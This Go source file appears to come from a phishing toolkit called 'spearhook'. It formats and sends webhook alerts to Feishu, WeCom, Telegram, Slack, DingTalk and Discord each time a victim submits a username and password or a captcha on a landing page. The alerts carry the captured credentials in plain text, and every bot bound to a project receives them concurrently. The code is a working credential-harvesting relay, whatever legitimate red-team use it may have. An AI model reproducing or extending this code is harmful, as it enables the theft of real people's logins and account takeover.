package platform

import (
	"bytes"
	"crypto/hmac"
	"crypto/sha256"
	"encoding/base64"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"strconv"
	"strings"
	"sync"
	"time"

	"gorm.io/gorm"
	"spearhook/models"
	"spearhook/utils"
)

// RobotNotifyEvent describes a credential/captcha submission to notify robots about.
type RobotNotifyEvent struct {
	ProjectName string
	Username    string
	Password    string
	Captcha     string
	LoginURL    string
}

// RobotPushResult is the outcome of one webhook delivery.
type RobotPushResult struct {
	Status         models.RobotPushStatus
	Message        string
	RequestPayload string
	ResponseStatus int
	ResponseBody   string
	ErrorMessage   string
}

// CleanRobotWebhook trims whitespace and stray quotes around a webhook URL.
func CleanRobotWebhook(value string) string {
	return strings.Trim(strings.TrimSpace(value), `'"`)
}

func truncateString(value string, max int) string {
	if max <= 0 || len(value) <= max {
		return value
	}
	return value[:max]
}

func stringifyPayload(payload map[string]any) string {
	encoded, err := json.Marshal(payload)
	if err != nil {
		return ""
	}
	return string(encoded)
}

// BuildRobotNotificationPayload mirrors the generated Flask templates exactly
// for all six push platforms, rendering text through utils.WebhookText.
func BuildRobotNotificationPayload(robot models.Robot, event RobotNotifyEvent) (map[string]any, error) {
	locale := utils.NormalizeWebhookLocale(robot.Locale)
	project := event.ProjectName
	username := event.Username
	password := event.Password
	captcha := event.Captcha
	loginURL := event.LoginURL
	isCaptcha := strings.TrimSpace(captcha) != ""

	titleKey := "title.credentials"
	placeholders := map[string]string{"project": project}
	labelKey := "label.credentials"
	detailValue := username + "/" + password
	if isCaptcha {
		titleKey = "title.captcha"
		placeholders = map[string]string{"project": project, "account": username}
		labelKey = "label.captcha"
		detailValue = captcha
	}
	title := utils.WebhookText(locale, titleKey, placeholders)
	label := utils.WebhookText(locale, labelKey, nil)
	action := utils.WebhookText(locale, "action.login", nil)

	switch robot.RobotType {
	case models.RobotTypeFeishu:
		return map[string]any{
			"msg_type": "interactive",
			"card": map[string]any{
				"header": map[string]any{
					"title":    map[string]any{"tag": "plain_text", "content": title},
					"template": "turquoise",
				},
				"config": map[string]any{
					"wide_screen_mode": true,
					"enable_forward":   true,
				},
				"elements": []map[string]any{
					{
						"tag": "div",
						"text": map[string]any{
							"tag":     "lark_md",
							"content": "*" + label + "*",
						},
					},
					{
						"tag": "div",
						"text": map[string]any{
							"tag":     "lark_md",
							"content": detailValue,
						},
					},
					{"tag": "hr"},
					{
						"tag": "action",
						"actions": []map[string]any{
							{
								"tag":  "button",
								"text": map[string]any{"tag": "plain_text", "content": action},
								"type": "default",
								"url":  loginURL,
							},
						},
					},
				},
			},
		}, nil

	case models.RobotTypeWecom:
		content := fmt.Sprintf("## %s\n```%s\n%s\n```\n---\n[%s](%s)\n\n", title, label, detailValue, action, loginURL)
		return map[string]any{
			"msgtype": "markdown_v2",
			"markdown_v2": map[string]any{
				"content": content,
			},
		}, nil

	case models.RobotTypeTelegram:
		loginLabel := utils.WebhookText(locale, "label.login_url", nil)
		text := fmt.Sprintf("%s\n\n%s：%s\n\n%s：%s", title, label, detailValue, loginLabel, loginURL)
		return map[string]any{
			"chat_id":                  strings.TrimSpace(robot.Secret),
			"text":                     text,
			"disable_web_page_preview": true,
		}, nil

	case models.RobotTypeSlack:
		detail := fmt.Sprintf("*%s*：%s", label, detailValue)
		if isCaptcha {
			userLabel := utils.WebhookText(locale, "label.username", nil)
			captchaLabel := utils.WebhookText(locale, "label.captcha", nil)
			detail = fmt.Sprintf("*%s*：%s\n*%s*：%s", userLabel, username, captchaLabel, captcha)
		}
		return map[string]any{
			"text": title,
			"blocks": []map[string]any{
				{"type": "header", "text": map[string]any{"type": "plain_text", "text": title}},
				{"type": "section", "text": map[string]any{"type": "mrkdwn", "text": detail}},
				{"type": "section", "text": map[string]any{"type": "mrkdwn", "text": fmt.Sprintf("<%s|%s>", loginURL, action)}},
			},
		}, nil

	case models.RobotTypeDingTalk:
		detail := fmt.Sprintf("%s：%s", label, detailValue)
		if isCaptcha {
			userLabel := utils.WebhookText(locale, "label.username", nil)
			captchaLabel := utils.WebhookText(locale, "label.captcha", nil)
			detail = fmt.Sprintf("%s：%s\n\n%s：%s", userLabel, username, captchaLabel, captcha)
		}
		return map[string]any{
			"msgtype": "markdown",
			"markdown": map[string]any{
				"title": title,
				"text":  fmt.Sprintf("### %s\n\n%s\n\n---\n\n[%s](%s)", title, detail, action, loginURL),
			},
		}, nil

	case models.RobotTypeDiscord:
		detail := fmt.Sprintf("%s：%s", label, detailValue)
		if isCaptcha {
			userLabel := utils.WebhookText(locale, "label.username", nil)
			captchaLabel := utils.WebhookText(locale, "label.captcha", nil)
			detail = fmt.Sprintf("%s：%s\n%s：%s", userLabel, username, captchaLabel, captcha)
		}
		return map[string]any{
			"content": title,
			"embeds": []map[string]any{
				{
					"title":       title,
					"description": detail,
					"color":       3447003,
					"url":         loginURL,
				},
			},
		}, nil

	default:
		return nil, fmt.Errorf("unsupported robot type: %s", robot.RobotType)
	}
}

// BuildRobotTestPayload builds a test message for a push channel.
func BuildRobotTestPayload(robot models.Robot, message string) (map[string]interface{}, error) {
	now := time.Now().Format("2006-01-02 15:04:05")
	locale := utils.NormalizeWebhookLocale(robot.Locale)
	title := utils.WebhookText(locale, "test.title", nil)
	messageLabel := utils.WebhookText(locale, "test.message", nil)
	timeLabel := utils.WebhookText(locale, "test.time", nil)

	switch robot.RobotType {
	case models.RobotTypeWecom:
		return map[string]interface{}{
			"msgtype": "markdown_v2",
			"markdown_v2": map[string]interface{}{
				"content": fmt.Sprintf("## %s\n```%s\n%s\n```\n---\n%s", title, messageLabel, message, now),
			},
		}, nil
	case models.RobotTypeFeishu:
		return map[string]interface{}{
			"msg_type": "interactive",
			"card": map[string]interface{}{
				"config": map[string]interface{}{
					"wide_screen_mode": true,
				},
				"header": map[string]interface{}{
					"template": "blue",
					"title": map[string]interface{}{
						"tag":     "plain_text",
						"content": title,
					},
				},
				"elements": []map[string]interface{}{
					{
						"tag": "div",
						"text": map[string]interface{}{
							"tag":     "lark_md",
							"content": fmt.Sprintf("**%s**\n%s", messageLabel, message),
						},
					},
					{
						"tag": "div",
						"text": map[string]interface{}{
							"tag":     "lark_md",
							"content": fmt.Sprintf("**%s**\n%s", timeLabel, now),
						},
					},
				},
			},
		}, nil
	case models.RobotTypeTelegram:
		chatID := strings.TrimSpace(robot.Secret)
		if chatID == "" {
			return nil, errors.New("telegram chat ID is required in the secret field")
		}
		return map[string]interface{}{
			"chat_id":                  chatID,
			"text":                     fmt.Sprintf("%s\n\n%s\n\n%s", title, message, now),
			"disable_web_page_preview": true,
		}, nil
	case models.RobotTypeSlack:
		return map[string]interface{}{
			"text": fmt.Sprintf("%s\n%s\n%s", title, message, now),
			"blocks": []map[string]interface{}{
				{"type": "header", "text": map[string]interface{}{"type": "plain_text", "text": title}},
				{"type": "section", "text": map[string]interface{}{"type": "mrkdwn", "text": fmt.Sprintf("*%s*\n%s", messageLabel, message)}},
				{"type": "context", "elements": []map[string]interface{}{{"type": "mrkdwn", "text": now}}},
			},
		}, nil
	case models.RobotTypeDingTalk:
		return map[string]interface{}{
			"msgtype": "markdown",
			"markdown": map[string]interface{}{
				"title": title,
				"text":  fmt.Sprintf("### %s\n\n%s\n\n---\n\n%s", title, message, now),
			},
		}, nil
	case models.RobotTypeDiscord:
		return map[string]interface{}{
			"content": title,
			"embeds": []map[string]interface{}{
				{
					"title":       title,
					"description": message,
					"color":       3447003,
					"footer":      map[string]interface{}{"text": now},
				},
			},
		}, nil
	default:
		return nil, fmt.Errorf("unsupported robot type: %s", robot.RobotType)
	}
}

// SignedWebhookURL appends timestamp and HMAC-SHA256 sign query parameters,
// shared by WeCom and DingTalk custom bot security settings.
func SignedWebhookURL(webhook string, secret string) (string, error) {
	parsed, err := url.Parse(webhook)
	if err != nil {
		return "", fmt.Errorf("invalid webhook URL: %w", err)
	}

	timestamp := strconv.FormatInt(time.Now().UnixMilli(), 10)
	stringToSign := timestamp + "\n" + secret
	hmacCode := hmac.New(sha256.New, []byte(secret))
	if _, err := hmacCode.Write([]byte(stringToSign)); err != nil {
		return "", fmt.Errorf("failed to sign webhook request: %w", err)
	}
	sign := base64.StdEncoding.EncodeToString(hmacCode.Sum(nil))

	query := parsed.Query()
	query.Set("timestamp", timestamp)
	query.Set("sign", sign)
	parsed.RawQuery = query.Encode()
	return parsed.String(), nil
}

// PostRobotWebhook performs the HTTP delivery and validates the response.
func PostRobotWebhook(webhookURL string, payload map[string]interface{}, message string) RobotPushResult {
	requestPayload := stringifyPayload(payload)
	body, err := json.Marshal(payload)
	if err != nil {
		return RobotPushResult{
			Status:         models.RobotPushStatusFailed,
			Message:        message,
			RequestPayload: requestPayload,
			ErrorMessage:   "failed to encode payload: " + err.Error(),
		}
	}

	req, err := http.NewRequest(http.MethodPost, webhookURL, bytes.NewReader(body))
	if err != nil {
		return RobotPushResult{
			Status:         models.RobotPushStatusFailed,
			Message:        message,
			RequestPayload: requestPayload,
			ErrorMessage:   "failed to create request: " + err.Error(),
		}
	}
	req.Header.Set("Content-Type", "application/json")

	client := &http.Client{Timeout: 10 * time.Second}
	resp, err := client.Do(req)
	if err != nil {
		return RobotPushResult{
			Status:         models.RobotPushStatusFailed,
			Message:        message,
			RequestPayload: requestPayload,
			ErrorMessage:   "webhook request failed: " + err.Error(),
		}
	}
	defer resp.Body.Close()

	responseBodyBytes, _ := io.ReadAll(io.LimitReader(resp.Body, 8192))
	responseBody := string(responseBodyBytes)
	if ok, errorMessage := WebhookResponseSucceeded(resp.StatusCode, responseBodyBytes); !ok {
		return RobotPushResult{
			Status:         models.RobotPushStatusFailed,
			Message:        message,
			RequestPayload: requestPayload,
			ResponseStatus: resp.StatusCode,
			ResponseBody:   truncateString(responseBody, 4000),
			ErrorMessage:   errorMessage,
		}
	}

	return RobotPushResult{
		Status:         models.RobotPushStatusSuccess,
		Message:        message,
		RequestPayload: requestPayload,
		ResponseStatus: resp.StatusCode,
		ResponseBody:   truncateString(responseBody, 4000),
	}
}

// WebhookResponseSucceeded validates platform-level error codes in a response.
func WebhookResponseSucceeded(statusCode int, body []byte) (bool, string) {
	if statusCode < 200 || statusCode >= 300 {
		return false, fmt.Sprintf("webhook returned HTTP %d", statusCode)
	}

	var data map[string]interface{}
	if err := json.Unmarshal(body, &data); err != nil || len(data) == 0 {
		return true, ""
	}
	if raw, ok := data["ok"]; ok {
		if success, boolean := raw.(bool); boolean && !success {
			return false, platformErrorMessage(data, "ok", raw)
		}
	}

	for _, key := range []string{"errcode", "code", "StatusCode"} {
		if raw, ok := data[key]; ok && !isZeroWebhookCode(raw) {
			return false, platformErrorMessage(data, key, raw)
		}
	}

	return true, ""
}

func isZeroWebhookCode(value interface{}) bool {
	switch typed := value.(type) {
	case float64:
		return typed == 0
	case int:
		return typed == 0
	case string:
		typed = strings.TrimSpace(typed)
		return typed == "" || typed == "0" || strings.EqualFold(typed, "ok")
	default:
		return value == nil
	}
}

func platformErrorMessage(data map[string]interface{}, codeKey string, code interface{}) string {
	for _, key := range []string{"errmsg", "msg", "message", "StatusMessage"} {
		if raw, ok := data[key]; ok && strings.TrimSpace(fmt.Sprint(raw)) != "" {
			return fmt.Sprintf("platform returned %s=%v: %v", codeKey, code, raw)
		}
	}
	return fmt.Sprintf("platform returned %s=%v", codeKey, code)
}

// SendRobotNotification signs (when needed), delivers, and returns the result.
func SendRobotNotification(robot models.Robot, event RobotNotifyEvent) RobotPushResult {
	message := "credential"
	if strings.TrimSpace(event.Captcha) != "" {
		message = "captcha"
	}
	payload, err := BuildRobotNotificationPayload(robot, event)
	if err != nil {
		return RobotPushResult{
			Status:       models.RobotPushStatusFailed,
			Message:      message,
			ErrorMessage: err.Error(),
		}
	}
	webhookURL := CleanRobotWebhook(robot.Webhook)
	if (robot.RobotType == models.RobotTypeWecom || robot.RobotType == models.RobotTypeDingTalk) && strings.TrimSpace(robot.Secret) != "" {
		webhookURL, err = SignedWebhookURL(webhookURL, robot.Secret)
		if err != nil {
			return RobotPushResult{
				Status:         models.RobotPushStatusFailed,
				Message:        message,
				RequestPayload: stringifyPayload(payload),
				ErrorMessage:   err.Error(),
			}
		}
	}
	return PostRobotWebhook(webhookURL, payload, message)
}

// SendRobotTestMessage sends a test message to the given robot.
func SendRobotTestMessage(robot models.Robot, customMessage string) RobotPushResult {
	message := strings.TrimSpace(customMessage)
	if message == "" {
		message = "Spearhook push channel test"
	}

	payload, err := BuildRobotTestPayload(robot, message)
	if err != nil {
		return RobotPushResult{
			Status:       models.RobotPushStatusFailed,
			Message:      message,
			ErrorMessage: err.Error(),
		}
	}

	webhookURL := CleanRobotWebhook(robot.Webhook)
	if (robot.RobotType == models.RobotTypeWecom || robot.RobotType == models.RobotTypeDingTalk) && strings.TrimSpace(robot.Secret) != "" {
		webhookURL, err = SignedWebhookURL(webhookURL, robot.Secret)
		if err != nil {
			return RobotPushResult{
				Status:         models.RobotPushStatusFailed,
				Message:        message,
				RequestPayload: stringifyPayload(payload),
				ErrorMessage:   err.Error(),
			}
		}
	}
	return PostRobotWebhook(webhookURL, payload, message)
}

// SaveRobotPushLog records one push attempt against the database.
func SaveRobotPushLog(db *gorm.DB, robot models.Robot, trigger string, result RobotPushResult) models.RobotPushLog {
	logEntry := models.RobotPushLog{
		RobotID:        robot.ID,
		RobotName:      robot.Name,
		RobotType:      robot.RobotType,
		Trigger:        trigger,
		Status:         result.Status,
		Message:        truncateString(result.Message, 2000),
		RequestPayload: truncateString(result.RequestPayload, 4000),
		ResponseStatus: result.ResponseStatus,
		ResponseBody:   truncateString(result.ResponseBody, 4000),
		ErrorMessage:   truncateString(result.ErrorMessage, 2000),
	}
	if db == nil {
		return logEntry
	}
	if err := db.Create(&logEntry).Error; err != nil {
		logEntry.ErrorMessage = strings.TrimSpace(logEntry.ErrorMessage + "; failed to save push log: " + err.Error())
	}
	return logEntry
}

// LoadProjectRobots loads all robots currently bound to a project from the DB
// so configuration changes take effect immediately without restarting runtime.
// Matches legacy Docker generator behavior: every bound robot is notified
// regardless of Robot.Status (new robots default to status="offline" in DB).
func LoadProjectRobots(db *gorm.DB, projectID uint) ([]models.Robot, error) {
	if db == nil {
		return nil, errors.New("database is not initialized")
	}
	var robots []models.Robot
	err := db.Model(&models.Robot{}).
		Joins("JOIN robot_projects ON robot_projects.robot_id = robots.id").
		Where("robot_projects.project_id = ?", projectID).
		Order("robots.id ASC").
		Find(&robots).Error
	return robots, err
}

// NotifyProjectRobots delivers a notification to every robot bound to the
// project concurrently and writes push logs. Callers typically invoke it in a
// goroutine so the landing page response is not blocked by webhook timeouts.
func NotifyProjectRobots(db *gorm.DB, projectID uint, event RobotNotifyEvent) []models.RobotPushLog {
	robots, err := LoadProjectRobots(db, projectID)
	if err != nil || len(robots) == 0 {
		return nil
	}
	logs := make([]models.RobotPushLog, len(robots))
	var wg sync.WaitGroup
	for i := range robots {
		wg.Add(1)
		go func(idx int, robot models.Robot) {
			defer wg.Done()
			result := SendRobotNotification(robot, event)
			logs[idx] = SaveRobotPushLog(db, robot, "credential", result)
		}(i, robots[i])
	}
	wg.Wait()
	return logs
}
